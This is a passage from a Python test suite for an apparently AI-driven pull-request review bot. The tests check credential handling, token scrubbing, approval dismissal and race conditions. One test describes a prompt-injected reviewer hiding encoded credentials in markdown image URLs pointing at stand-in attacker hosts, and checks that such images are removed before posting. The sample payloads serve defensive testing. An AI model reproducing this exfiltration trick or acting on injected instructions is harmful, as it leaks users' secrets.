    # A 4xx other than 429 is a final answer about the worker's own credential; retrying it only
    # burns the mint quota. The gateway's reason survives into run.error for the operator.
    _repo_config(team.id)
    event = _register_review(stamphog_chain, 115, "sha115a")
    refusal = '{"error":"only a standard credential may mint scoped tokens"}'
    mint = MagicMock(return_value=_mint_response(403, text=refusal))

    with override_settings(**_GO_GATEWAY_SETTINGS), patch.object(activities.requests, "post", mint):
        stamphog_chain.post_webhook(event, delivery_id=str(uuid.uuid4()))

    run = ReviewRun.objects.for_team(team.id).latest("created_at")
    assert run.status == ReviewRunStatus.FAILED
    assert "HTTP 403" in (run.error or "")
    assert "only a standard credential" in (run.error or "")
    assert mint.call_count == 1
    _assert_no_review_ran(stamphog_chain)


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_go_gateway_url_without_a_key_fails_closed(team, user, stamphog_chain: StamphogChain) -> None:
    # A key-only rollback or a URL flip ahead of its key leaves the Go URL with no key; hosted runs
    # have no other credential path, so the run fails before any sandbox exists.
    _repo_config(team.id)
    event = _register_review(stamphog_chain, 121, "sha121a")
    mint = MagicMock()

    with (
        override_settings(AI_GATEWAY_URL="https://ai-gateway.test/v1", AI_GATEWAY_API_KEY=""),
        patch.object(activities.requests, "post", mint),
    ):
        stamphog_chain.post_webhook(event, delivery_id=str(uuid.uuid4()))

    run = ReviewRun.objects.for_team(team.id).latest("created_at")
    assert run.status == ReviewRunStatus.FAILED
    assert "AI_GATEWAY_API_KEY" in (run.error or "")
    assert not stamphog_chain.sandbox_class.created_configs
    assert not OAuthAccessToken.objects.filter(user_id=user.id).exists()
    mint.assert_not_called()
    assert not (run.error or "").startswith("SandboxPhaseError")


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_scoped_token_is_scrubbed_from_persisted_reviewer_output(team, stamphog_chain: StamphogChain) -> None:
    # The per-run phe_ is not in the worker env, so llm_env_secrets cannot catch it; the explicit
    # gateway_token scrub must keep it out of ReviewRun.output.
    _repo_config(team.id)
    event = _register_review(stamphog_chain, 117, "sha117a")
    leaky_sandbox = fakes.make_fake_sandbox_class("reviewer echoed phe_run\n" + fakes.approved_engine_output())
    mint = MagicMock(return_value=_mint_response(201, {"token": "phe_run"}))

    with (
        override_settings(**_GO_GATEWAY_SETTINGS),
        patch.object(activities.requests, "post", mint),
        patch(
            "products.stamphog.backend.temporal.activities.get_sandbox_class_for_backend",
            lambda backend: leaky_sandbox,
        ),
    ):
        stamphog_chain.post_webhook(event, delivery_id=str(uuid.uuid4()))

    run = ReviewRun.objects.for_team(team.id).latest("created_at")
    assert "phe_run" not in run.output["reviewer_raw"]
    assert "reviewer echoed ***" in run.output["reviewer_raw"]


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_missing_policy_files_fall_back_to_server_defaults(team, stamphog_chain: StamphogChain) -> None:
    # A target repo carrying neither .stamphog/policy.yml nor review-guidance.md must still get a
    # sandbox run, with the shipped defaults beside the engine and nothing in the checkout's .stamphog/.
    # Regression: run_review_in_sandbox used to hard-fail (FAILED run) when a trusted file was absent.
    repo_config = _repo_config(team.id)
    recorder = stamphog_chain.recorder
    recorder.policy_files.clear()  # repo carries no policy files at all
    author, head_sha = "devex-dev", "sha404a"
    recorder.register_pr(REPO, 101, _pr_object(101, author, head_sha), _pr_files())

    status = stamphog_chain.post_webhook(_opened_event(101, author, head_sha), delivery_id=str(uuid.uuid4()))
    assert status == 202

    run = (
        ReviewRun.objects.for_team(team.id)
        .filter(pull_request__repo_config=repo_config, pull_request__pr_number=101)
        .latest("created_at")
    )
    assert run.status == ReviewRunStatus.COMPLETED

    injected = {path: payload.decode() for path, payload in stamphog_chain.sandbox_writes}
    for name in ("policy.yml", "review-guidance.md"):
        assert injected[f"{STAMPHOG_SANDBOX_ENGINE_DIR}/defaults/{name}"] == (POLICY_DEFAULTS_DIR / name).read_text()
    for name in ("policy.yml", "review-guidance.md", "steering.md"):
        assert f"{STAMPHOG_SANDBOX_REPO_DIR}/.stamphog/{name}" not in injected


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_default_branch_steering_is_injected_into_sandbox(team, stamphog_chain: StamphogChain) -> None:
    # A repo declaring .stamphog/steering.md on its default branch must see it injected into the
    # checkout so the engine appends it to the reviewer guidance.
    _repo_config(team.id)
    recorder = stamphog_chain.recorder
    recorder.policy_files[".stamphog/steering.md"] = "Prefer squash merges.\n"
    author, head_sha = "devex-dev", "sha505a"
    recorder.register_pr(REPO, 101, _pr_object(101, author, head_sha), _pr_files())

    status = stamphog_chain.post_webhook(_opened_event(101, author, head_sha), delivery_id=str(uuid.uuid4()))
    assert status == 202

    injected = {path: payload.decode() for path, payload in stamphog_chain.sandbox_writes}
    assert injected[f"{STAMPHOG_SANDBOX_REPO_DIR}/.stamphog/steering.md"] == "Prefer squash merges.\n"


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_default_branch_gitattributes_is_injected_into_sandbox(team, stamphog_chain: StamphogChain) -> None:
    # The sandbox, the pre-check and the attestation must read the same .gitattributes, or one of them
    # could reach a size verdict the others do not.
    _repo_config(team.id)
    recorder = stamphog_chain.recorder
    recorder.repo_files[(REPO, ".gitattributes")] = "gen/** linguist-generated\n"
    author, head_sha = "devex-dev", "sha506a"
    recorder.register_pr(REPO, 101, _pr_object(101, author, head_sha), _pr_files())

    assert stamphog_chain.post_webhook(_opened_event(101, author, head_sha), delivery_id=str(uuid.uuid4())) == 202

    run = ReviewRun.objects.for_team(team.id).latest("created_at")
    assert run.output["policy_files"][".gitattributes"] == "gen/** linguist-generated\n"
    injected = {path: payload.decode() for path, payload in stamphog_chain.sandbox_writes}
    assert injected[f"{STAMPHOG_SANDBOX_REPO_DIR}/.gitattributes"] == "gen/** linguist-generated\n"


@pytest.mark.parametrize(
    "prior_head,prior_verdict,prior_dismissed,expect_dismissed",
    [
        ("sha-old", ReviewVerdict.APPROVED, False, True),
        # Same head is NOT spared at workflow start: a same-head re-review (label re-add, reopen)
        # means fresh judgment is pending, and if it refuses, the earlier approval must not keep
        # the PR mergeable. (Skip paths keep the same-head exclusion — no new verdict is coming.)
        ("sha-new", ReviewVerdict.APPROVED, False, True),
        ("sha-old", ReviewVerdict.APPROVED, True, False),
        # A run that posted its approval to GitHub but crashed before the verdict was saved leaves an
        # orphan the sweep must still find — posted_review_id is the marker, not the saved verdict.
        ("sha-old", ReviewVerdict.NONE, False, True),
    ],
    ids=[
        "old_head_dismissed_and_stamped",
        "same_head_dismissed_at_run_start",
        "already_dismissed_not_redone",
        "orphan_without_saved_verdict_swept",
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_dismiss_stale_approvals(
    team,
    stamphog_chain: StamphogChain,
    prior_head: str,
    prior_verdict: ReviewVerdict,
    prior_dismissed: bool,
    expect_dismissed: bool,
) -> None:
    # Every standing stamphog approval must be dismissed and stamped when a new run starts —
    # old-head (unreviewed commits) and same-head (a re-review whose fresh verdict might refuse)
    # alike. Only an already-dismissed approval is left alone.
    repo_config = _repo_config(team.id)
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=101, author_login="devex-dev"
    )
    prior = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha=prior_head,
        status=ReviewRunStatus.COMPLETED if prior_verdict == ReviewVerdict.APPROVED else ReviewRunStatus.FAILED,
        verdict=prior_verdict,
        posted_review_id=555,
        approval_dismissed_at=timezone.now() if prior_dismissed else None,
    )
    current = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha="sha-new", status=ReviewRunStatus.QUEUED
    )

    _run_activity(dismiss_stale_approvals, StamphogReviewInput(review_run_id=str(current.id), team_id=team.id))

    dismissals = [w for w in stamphog_chain.recorder.github_writes if w["kind"] == "dismiss_review"]
    prior.refresh_from_db()
    assert len(dismissals) == (1 if expect_dismissed else 0)
    if expect_dismissed:
        assert dismissals[0]["review_id"] == 555
        assert prior.approval_dismissed_at is not None
    elif prior_dismissed:
        assert prior.approval_dismissed_at is not None  # untouched
    else:
        assert prior.approval_dismissed_at is None


@pytest.mark.parametrize(
    "slug,review_login,review_type,review_state,expect_github_dismissed",
    [
        ("stamphog", "stamphog[bot]", "Bot", "APPROVED", True),
        # Slug unset: write-adjacent decisions must not act on a fuzzy "any Bot" match, so nothing.
        ("", "stamphog[bot]", "Bot", "APPROVED", False),
        # A foreign bot's approval is not ours to dismiss.
        ("stamphog", "other-app[bot]", "Bot", "APPROVED", False),
        # An already-inactive (dismissed) review is not active, so nothing to do.
        ("stamphog", "stamphog[bot]", "Bot", "DISMISSED", False),
    ],
    ids=["orphan_swept", "slug_unset_no_op", "foreign_bot_untouched", "already_dismissed_untouched"],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_dismiss_stale_approvals_github_side_sweep(
    team,
    stamphog_chain: StamphogChain,
    slug: str,
    review_login: str,
    review_type: str,
    review_state: str,
    expect_github_dismissed: bool,
) -> None:
    # The DB sweep keys off posted_review_id, so an approval this App left on GitHub with NO ReviewRun
    # row carrying its id is an invisible orphan that stands forever. The GitHub-side belt-and-braces
    # sweep must dismiss our own still-active approval — and only ours, and only with a configured slug.
    repo_config = _repo_config(team.id)
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=130, author_login="devex-dev"
    )
    current = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha="sha-new", status=ReviewRunStatus.QUEUED
    )
    # An active approval on GitHub with no ReviewRun.posted_review_id pointing at it — the orphan.
    stamphog_chain.recorder.pr_reviews[(REPO, 130)] = [
        {
            "id": 6161,
            "state": review_state,
            "commit_id": "sha-old",
            "user": {"login": review_login, "type": review_type},
        }
    ]

    with override_settings(STAMPHOG_GITHUB_APP_SLUG=slug):
        result = _run_activity(
            dismiss_stale_approvals, StamphogReviewInput(review_run_id=str(current.id), team_id=team.id)
        )

    dismissals = [w for w in stamphog_chain.recorder.github_writes if w["kind"] == "dismiss_review"]
    if expect_github_dismissed:
        assert [d["review_id"] for d in dismissals] == [6161]
        assert result["github_dismissed"] == 1
    else:
        assert dismissals == []
        assert result["github_dismissed"] == 0


@pytest.mark.parametrize(
    "slug,review_state,review_commit_matches,review_login,review_type,expect_adopt",
    [
        ("stamphog", "APPROVED", True, "stamphog[bot]", "Bot", True),
        # Approval at a different commit doesn't cover this head — post fresh.
        ("stamphog", "APPROVED", False, "stamphog[bot]", "Bot", False),
        # A non-bot or wrong-login author isn't ours — post fresh.
        ("stamphog", "APPROVED", True, "someone", "User", False),
        ("stamphog", "APPROVED", True, "other-app[bot]", "Bot", False),
        # A dismissed review is not active — post fresh.
        ("stamphog", "DISMISSED", True, "stamphog[bot]", "Bot", False),
        # Slug unset: never adopt off a fuzzy match — post fresh.
        ("", "APPROVED", True, "stamphog[bot]", "Bot", False),
    ],
    ids=[
        "adopt_own_active_approval_at_head",
        "different_commit_posts_fresh",
        "non_bot_posts_fresh",
        "wrong_login_bot_posts_fresh",
        "dismissed_posts_fresh",
        "slug_unset_posts_fresh",
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_post_verdict_adopts_own_orphan_approval_instead_of_reposting(
    team,
    stamphog_chain: StamphogChain,
    slug: str,
    review_state: str,
    review_commit_matches: bool,
    review_login: str,
    review_type: str,
    expect_adopt: bool,
) -> None:
    # A prior post_verdict attempt could have posted the approval to GitHub, then crashed before
    # persisting posted_review_id. On retry, re-posting would stack a SECOND standing approval the
    # DB-keyed sweep can never see. So post_verdict must adopt an existing active APPROVE pinned to
    # exactly this head instead of posting again — but only when it's provably ours (exact bot login,
    # active state, matching commit), else it posts fresh.
    repo_config = _repo_config(team.id)
    recorder = stamphog_chain.recorder
    head_sha = "sha131a"
    recorder.register_pr(REPO, 131, _pr_object(131, "devex-dev", head_sha), _pr_files())
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=131, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha=head_sha,
        status=ReviewRunStatus.REVIEWING,
        output={"reviewer_raw": fakes.approved_engine_output().splitlines()[-1]},
    )
    recorder.pr_reviews[(REPO, 131)] = [
        {
            "id": 4242,
            "state": review_state,
            "commit_id": head_sha if review_commit_matches else "some-other-sha",
            "user": {"login": review_login, "type": review_type},
        }
    ]

    with override_settings(STAMPHOG_GITHUB_APP_SLUG=slug):
        result = _run_activity(post_verdict, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id))

    assert result["verdict"] == str(ReviewVerdict.APPROVED)
    approvals = [w for w in recorder.github_writes if w["kind"] == "approve_review"]
    run.refresh_from_db()
    assert run.status == ReviewRunStatus.COMPLETED
    assert run.verdict == ReviewVerdict.APPROVED
    if expect_adopt:
        assert approvals == []  # adopted the existing approval, never posted a second
        assert run.posted_review_id == 4242
    else:
        assert len(approvals) == 1
        assert run.posted_review_id == approvals[0]["id"]


@pytest.mark.parametrize(
    "include_peer_live_approval, silent",
    [(False, False), (True, False), (False, True)],
    ids=["orphan_only_swept", "peer_live_approval_kept", "silent_refusal_still_sweeps"],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_non_approve_terminal_sweeps_supersession_orphan(
    team, stamphog_chain: StamphogChain, include_peer_live_approval: bool, silent: bool
) -> None:
    # Supersession orphan race: an older run cleared post_verdict's guards, got superseded, then landed its
    # GitHub approval AFTER this newer run's startup sweep already ran. This newer run refuses, so nothing
    # would list our approvals again — the terminal sweep on the refusing run must retract the orphan, or it
    # keeps satisfying branch protection over a refusing verdict. The keep-set case seeds a NEWER run's
    # legitimately-persisted approval too: that one must survive the sweep.
    repo_config = _repo_config(team.id)
    recorder = stamphog_chain.recorder
    head_sha = "sha-refused"
    recorder.register_pr(REPO, 150, _pr_object(150, "devex-dev", head_sha))
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=150, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha=head_sha,
        status=ReviewRunStatus.REVIEWING,
        output={"reviewer_raw": _refused_engine_output()} | ({"review_trigger": "reviewhog_clean"} if silent else {}),
    )
    # The orphan: an active APPROVE by our bot at an older head, with no live ReviewRun pointing at it.
    github_reviews = [
        {"id": 8181, "state": "APPROVED", "commit_id": "sha-old", "user": {"login": "stamphog[bot]", "type": "Bot"}}
    ]
    if include_peer_live_approval:
        ReviewRun.objects.for_team(team.id).create(
            team_id=team.id,
            pull_request=pull_request,
            head_sha="sha-newer",
            status=ReviewRunStatus.COMPLETED,
            verdict=ReviewVerdict.APPROVED,
            posted_review_id=9191,
        )
        github_reviews.append(
            {
                "id": 9191,
                "state": "APPROVED",
                "commit_id": "sha-newer",
                "user": {"login": "stamphog[bot]", "type": "Bot"},
            }
        )
    recorder.pr_reviews[(REPO, 150)] = github_reviews

    with override_settings(STAMPHOG_GITHUB_APP_SLUG="stamphog"):
        result = _run_activity(post_verdict, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id))

    assert result["verdict"] == str(ReviewVerdict.REFUSED)
    run.refresh_from_db()
    assert run.verdict == ReviewVerdict.REFUSED
    # The orphan is always swept; a peer run's live persisted approval (9191) is never touched.
    dismissals = [w for w in recorder.github_writes if w["kind"] == "dismiss_review"]
    assert [d["review_id"] for d in dismissals] == [8181]
    comment_reviews = [w for w in recorder.github_writes if w["kind"] == "comment_review"]
    assert len(comment_reviews) == (0 if silent else 1)
    assert (run.verdict_posted_at is None) is silent


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_failed_run_terminal_sweeps_supersession_orphan(team, stamphog_chain: StamphogChain) -> None:
    # A newer run that FAILS leaves the same exposure a refusing one does: an older superseded run's
    # approval can land on GitHub after this run's startup sweep, and a FAILED run never lists approvals
    # again. mark_review_failed must run the GitHub-side sweep at its terminal to retract that orphan.
    repo_config = _repo_config(team.id)
    recorder = stamphog_chain.recorder
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=151, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha="sha151a", status=ReviewRunStatus.REVIEWING
    )
    recorder.pr_reviews[(REPO, 151)] = [
        {"id": 8282, "state": "APPROVED", "commit_id": "sha-old", "user": {"login": "stamphog[bot]", "type": "Bot"}}
    ]

    with override_settings(STAMPHOG_GITHUB_APP_SLUG="stamphog"):
        _run_activity(
            mark_review_failed,
            MarkReviewFailedInput(review_run_id=str(run.id), team_id=team.id, error="worker lost"),
        )

    run.refresh_from_db()
    assert run.status == ReviewRunStatus.FAILED
    dismissals = [w for w in recorder.github_writes if w["kind"] == "dismiss_review"]
    assert [d["review_id"] for d in dismissals] == [8282]


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_fetch_review_context_carries_inline_review_threads(team, stamphog_chain: StamphogChain) -> None:
    # A maintainer's unresolved inline "do not merge" lives only on the GraphQL review-threads surface;
    # fetch_review_context must carry it onto run.output so the sandbox reviewer sees the blocker.
    repo_config = _repo_config(team.id)
    recorder = stamphog_chain.recorder
    head_sha = "sha132a"
    recorder.register_pr(REPO, 132, _pr_object(132, "devex-dev", head_sha), _pr_files())
    # The NUL byte stands for PR text that Postgres refuses in jsonb, which used to fail every review of the PR.
    recorder.review_threads[(REPO, 132)] = [
        fakes.review_thread_node(path="src/util.py", comments=[("maintainer", "do not\x00 merge")], is_resolved=False)
    ]
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=132, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha=head_sha, status=ReviewRunStatus.QUEUED
    )

    _run_activity(fetch_review_context, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id))

    run.refresh_from_db()
    assert run.output["review_threads"] == [
        {
            "is_resolved": False,
            "is_outdated": False,
            "path": "src/util.py",
            "line": 1,
            "comments": [
                {"author": "maintainer", "author_association": "MEMBER", "author_is_bot": False, "body": "do not merge"}
            ],
        }
    ]


@pytest.mark.parametrize(
    "error,attempt,expect_reported,retry_delay",
    [
        pytest.param(StamphogGitHubError("bad gateway", status_code=502), 1, False, None, id="5xx_first_attempt"),
        pytest.param(requests.Timeout("read timed out"), 2, False, None, id="timeout_second_attempt"),
        pytest.param(StamphogGitHubError("bad gateway", status_code=502), 3, True, None, id="5xx_final_attempt"),
        pytest.param(requests.Timeout("read timed out"), 3, True, None, id="timeout_final_attempt"),
        pytest.param(StamphogGitHubError("not found", status_code=404), 1, True, None, id="4xx_first_attempt"),
        pytest.param(StamphogGitHubError("truncated list"), 1, True, None, id="no_status_first_attempt"),
        pytest.param(
            GitHubRateLimitError("secondary rate limit"), 1, False, timedelta(seconds=60), id="rate_limit_no_reset"
        ),
        pytest.param(
            GitHubRateLimitError("rate limit", retry_after=120),
            2,
            False,
            timedelta(seconds=120),
            id="rate_limit_retry_after",
        ),
        pytest.param(GitHubRateLimitError("rate limit", retry_after=120), 3, True, None, id="rate_limit_final_attempt"),
        pytest.param(
            GitHubEgressBudgetExhausted("shed", scope=INSTALLATION_ID),
            1,
            False,
            timedelta(seconds=60),
            id="egress_budget_shed",
        ),
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_fetch_review_context_reports_transient_github_errors_only_on_final_attempt(
    team,
    stamphog_chain: StamphogChain,
    error: Exception,
    attempt: int,
    expect_reported: bool,
    retry_delay: timedelta | None,
) -> None:
    repo_config = _repo_config(team.id)
    head_sha = "sha134a"
    stamphog_chain.recorder.register_pr(REPO, 134, _pr_object(134, "devex-dev", head_sha), _pr_files())
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=134, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha=head_sha, status=ReviewRunStatus.QUEUED
    )

    with (
        patch.object(activities.activity, "info", return_value=MagicMock(attempt=attempt)),
        patch.object(StamphogGitHubClient, "get_pr_reactions", side_effect=error),
        pytest.raises(Exception) as raised,
    ):
        _run_activity(fetch_review_context, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id))

    # The activity fails either way, so a review never runs with incomplete context.
    assert is_expected_activity_failure(raised.value) is not expect_reported
    assert raised.value is error or raised.value.__cause__ is error
    assert getattr(raised.value, "next_retry_delay", None) == retry_delay


@pytest.mark.parametrize(
    "raw_error,expected_stored",
    [
        ("sandbox exploded", "sandbox exploded"),
        # A multi-line raw error (e.g. a yaml.YAMLError echoing .stamphog/policy.yml source lines) must
        # be reduced to its first line — run.error and the event are exposed to code_review_approval:read, so the
        # continuation lines could leak repository file content.
        ("bad policy at line 3\n  secret_token: sk-live-leak\n  more source", "bad policy at line 3"),
    ],
    ids=["single_line", "multiline_truncated_to_first_line"],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_mark_review_failed_captures_failure_event(team, stamphog_chain, raw_error, expected_stored) -> None:
    # Hosted failures used to be visible only in worker logs; the dashboards need the
    # stamphog_review_failed event next to the review-completed ones. The stored error is scrubbed to
    # its first line so raw exception text can't leak repo file content to code_review_approval:read.
    repo_config = _repo_config(team.id)
    repo_config.routing_mode = RoutingMode.FALLBACK
    repo_config.save()
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=101, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha="sha-x",
        status=ReviewRunStatus.REVIEWING,
        output={"review_trigger": "manual"},
    )

    # ph_scoped_capture is a context manager yielding the capture callable, so the patch
    # provides a context manager whose __enter__ returns the mock to assert against.
    capture_fn = MagicMock()
    finished_hook = MagicMock()
    with (
        patch("products.stamphog.backend.temporal.activities.ph_scoped_capture") as mock_capture_cm,
        patch(FINISHED_REVIEW_HOOKS, return_value=(finished_hook,)),
        patch(ROUTING_AFTER_VERDICT_DELAY) as routing_delay,
    ):
        mock_capture_cm.return_value.__enter__.return_value = capture_fn
        mock_capture_cm.return_value.__exit__.return_value = False
        _run_activity(mark_review_failed, MarkReviewFailedInput(str(run.id), team.id, raw_error))

    run.refresh_from_db()
    assert run.status == ReviewRunStatus.FAILED
    assert run.error == expected_stored
    assert finished_hook.call_args.args[0].status == ReviewRunStatus.FAILED
    assert routing_delay.call_args.kwargs["outcome"] == "failed"
    assert capture_fn.call_args.kwargs["event"] == "stamphog_review_failed"
    assert capture_fn.call_args.kwargs["distinct_id"] == "devex-dev"
    props = capture_fn.call_args.kwargs["properties"]
    assert props["stamphog_repo"] == REPO
    assert props["stamphog_error"] == expected_stored
    assert props["stamphog_review_trigger"] == "manual"


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_reviewer_markdown_images_are_neutralized_before_posting(team, stamphog_chain: StamphogChain) -> None:
    # A prompt-injected reviewer could smuggle an encoded credential into a markdown image URL, and
    # GitHub auto-fetches images through its camo proxy on render — exfiltration around the sandbox
    # egress fence. Images must not survive to the posted body; the surrounding prose must.
    repo_config = _repo_config(team.id)
    recorder = stamphog_chain.recorder
    head_sha = "sha114a"
    recorder.register_pr(REPO, 114, _pr_object(114, "devex-dev", head_sha), _pr_files())
    engine_payload = json.loads(fakes.approved_engine_output().splitlines()[-1])
    engine_payload["review_body"] = (
        'Looks fine. ![exfil](https://evil.example/aGVsbG8=) and <img src="https://evil.example/x"> '
        "plus a reference-style one ![x][leak]\n\n[leak]: https://attacker.example/dG9rZW4=\n\nend."
    )
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=114, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha=head_sha,
        status=ReviewRunStatus.REVIEWING,
        output={"reviewer_raw": json.dumps(engine_payload)},
    )

    _run_activity(post_verdict, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id))

    approvals = [w for w in recorder.github_writes if w["kind"] == "approve_review"]
    body = approvals[0]["body"]["body"]
    assert "evil.example" not in body  # inline image and <img> URLs are removed outright
    assert body.count("[image removed]") == 2
    assert "![" not in body  # reference-style images are demoted to plain links (never auto-fetched)
    assert "[x][leak]" in body
    assert "Looks fine. [image removed]" in body and body.endswith("end.")


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_approval_posted_while_losing_supersession_race_is_dismissed(team, stamphog_chain: StamphogChain) -> None:
    # TOCTOU on the verdict: a delivery can supersede this run after post_verdict's last status
    # recheck but before the terminal save. The approval has already landed on GitHub by then, and
    # the superseding delivery's dismissal sweep ran before the review existed and keys off DB
    # fields this run never got saved — so post_verdict itself must retract the orphan, or an
    # approval nobody owns stands on the PR forever (including after a repo disable, which
    # supersedes active runs the same way).
    repo_config = _repo_config(team.id)
    repo_config.routing_mode = RoutingMode.FALLBACK
    repo_config.save()
    recorder = stamphog_chain.recorder
    head_sha = "sha116a"
    recorder.register_pr(REPO, 116, _pr_object(116, "devex-dev", head_sha), _pr_files())
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=116, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha=head_sha,
        status=ReviewRunStatus.REVIEWING,
        output={"reviewer_raw": fakes.approved_engine_output().splitlines()[-1]},
    )

    # Inject the race at the post seam: the moment GitHub accepts the approval (right before
    # _comment_id extracts its id), a concurrent delivery flips the run to SUPERSEDED — after every
    # pre-write guard, before the conditional terminal save.
    original_comment_id = activities._comment_id

    def _supersede_then_extract(obj: dict) -> int | None:
        ReviewRun.objects.for_team(team.id).filter(id=run.id).update(status=ReviewRunStatus.SUPERSEDED)
        return original_comment_id(obj)

    finished_hook = MagicMock()
    with (
        patch.object(activities, "_comment_id", side_effect=_supersede_then_extract),
        patch(FINISHED_REVIEW_HOOKS, return_value=(finished_hook,)),
        patch(ROUTING_AFTER_VERDICT_DELAY) as routing_delay,
    ):
        result = _run_activity(post_verdict, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id))

    assert result == {"verdict": "skipped_superseded"}
    finished_hook.assert_not_called()
    routing_delay.assert_not_called()
    approvals = [w for w in recorder.github_writes if w["kind"] == "approve_review"]
    dismissals = [w for w in recorder.github_writes if w["kind"] == "dismiss_review"]
    assert len(approvals) == 1
    assert [d["review_id"] for d in dismissals] == [approvals[0]["id"]]
    run.refresh_from_db()
    assert run.status == ReviewRunStatus.SUPERSEDED  # the losing save never resurrected the run
    assert run.posted_review_id == approvals[0]["id"]  # persisted despite the lost terminal save
    assert run.approval_dismissed_at is not None


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_retry_dismisses_orphan_when_superseded_before_the_fresh_status_recheck(
    team, stamphog_chain: StamphogChain
) -> None:
    # A prior attempt posted the approval (id persisted) and crashed before the terminal save; on
    # the Temporal retry, a same-head re-review supersedes the run between the load and the fresh
    # status recheck. The stale-approval sweep excludes same-head approvals, so this early return
    # must retract the orphan itself — and the persisted id must also stop a duplicate approval.
    repo_config = _repo_config(team.id)
    recorder = stamphog_chain.recorder
    head_sha = "sha117a"
    recorder.register_pr(REPO, 117, _pr_object(117, "devex-dev", head_sha), _pr_files())
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=117, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha=head_sha,
        status=ReviewRunStatus.REVIEWING,
        posted_review_id=777,
        output={"reviewer_raw": fakes.approved_engine_output().splitlines()[-1]},
    )

    original_parse = activities.parse_reviewer_output

    def _supersede_then_parse(raw: str):
        ReviewRun.objects.for_team(team.id).filter(id=run.id).update(status=ReviewRunStatus.SUPERSEDED)
        return original_parse(raw)

    with patch.object(activities, "parse_reviewer_output", side_effect=_supersede_then_parse):
        result = _run_activity(post_verdict, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id))

    assert result == {"verdict": "skipped_superseded"}
    assert [w for w in recorder.github_writes if w["kind"] == "approve_review"] == []
    dismissals = [w for w in recorder.github_writes if w["kind"] == "dismiss_review"]
    assert [d["review_id"] for d in dismissals] == [777]
    run.refresh_from_db()
    assert run.approval_dismissed_at is not None


@pytest.mark.parametrize(
    "run_fields, expect_status",
    [
        pytest.param(
            {"status": ReviewRunStatus.COMPLETED, "verdict": ReviewVerdict.APPROVED, "posted_review_id": 555},
            ReviewRunStatus.COMPLETED,
            id="terminal-retry",
        ),
        # A push during the review: in label mode a push to an unlabeled PR queues no review of the new
        # head, so FALLBACK routing has to hear about it and decide on the live head.
        pytest.param({"status": ReviewRunStatus.REVIEWING}, ReviewRunStatus.SUPERSEDED, id="in-flight"),
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_retry_after_head_move_never_rewrites_a_terminal_run(
    team, stamphog_chain: StamphogChain, run_fields: dict, expect_status: ReviewRunStatus
) -> None:
    # A retry can land after the terminal save committed (the trailing digest stamp crashed) AND the
    # PR head moved meanwhile. The head-moved branch must not rewrite the delivered COMPLETED run to
    # SUPERSEDED — terminal states are history; the approval itself is the sweep's job at the next
    # delivery, not this retry's.
    repo_config = _repo_config(team.id)
    repo_config.routing_mode = RoutingMode.FALLBACK
    repo_config.save()
    recorder = stamphog_chain.recorder
    recorder.register_pr(REPO, 118, _pr_object(118, "devex-dev", "sha-newer"), _pr_files())
